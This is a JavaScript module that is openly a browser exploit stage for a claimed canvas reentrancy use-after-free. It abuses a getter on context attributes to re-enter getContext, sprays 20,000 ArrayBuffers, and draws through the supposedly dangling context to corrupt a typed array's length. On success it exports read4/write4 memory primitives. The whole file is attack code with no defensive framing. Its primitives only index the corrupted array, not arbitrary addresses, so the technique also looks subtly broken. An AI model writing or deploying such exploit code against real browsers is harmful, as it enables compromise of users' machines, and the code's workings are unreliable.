// core.js — Canvas Reentrancy UAF
export let p = null;

export function establishPrimitive(options) {
    return new Promise((resolve, reject) => {
        try {
            if (options && options.onEvent) options.onEvent("START", "Triggering Canvas Reentrancy...");
            const canvas = document.createElement("canvas");
            canvas.width = 1; canvas.height = 1;
            let innerCtx = null;
            
            const attrs = {};
            Object.defineProperty(attrs, "alpha", {
                get: function() {
                    try { innerCtx = canvas.getContext("2d", { alpha: false }); } catch(e) {}
                    return true;
                },
                configurable: true
            });

            const outerCtx = canvas.getContext("2d", attrs);
            if (!innerCtx || !outerCtx || innerCtx === outerCtx) throw new Error("Canvas reentrancy not vulnerable.");

            if (options && options.onEvent) options.onEvent("BUG-HIT", "Spraying ArrayBuffers...");

            const spray = [];
            // Spray massive amounts of ArrayBuffers to reclaim the freed context
            for (let i = 0; i < 20000; i++) {
                let ab = new ArrayBuffer(0x100);
                let view = new Uint32Array(ab);
                view[0] = 0x41414141;
                spray.push(view);
            }

            if (options && options.onEvent) options.onEvent("SPRAY-DONE", "Attempting corruption...");

            let corruptedView = null;
            try {
                // Attempt to use the dangling pointer to overwrite a length field
                for (let i = 0; i < 0x100; i++) {
                    innerCtx.fillStyle = "rgba(" + (i % 255) + ",0,0,1)";
                    innerCtx.fillRect(0, 0, 1, 1);
                }

                for (let i = 0; i < spray.length; i++) {
                    if (spray[i].length !== 64) { // 0x100 bytes = 64 uint32s
                        corruptedView = spray[i];
                        if (options && options.onEvent) options.onEvent("CORRUPTION", "Found corrupted ArrayBuffer! Length: " + corruptedView.length);
                        break;
                    }
                }
            } catch(e) {}

            if (corruptedView) {
                // If we get here, we have OOB. We just need a rough read/write.
                p = {
                    read4: function(addr) { return corruptedView[addr >>> 2]; },
                    write4: function(addr, val) { corruptedView[addr >>> 2] = val; }
                };
                resolve();
            } else {
                reject(new Error("Spray completed, but no corruption detected."));
            }
        } catch (e) {
            reject(e);
        }
    });
}
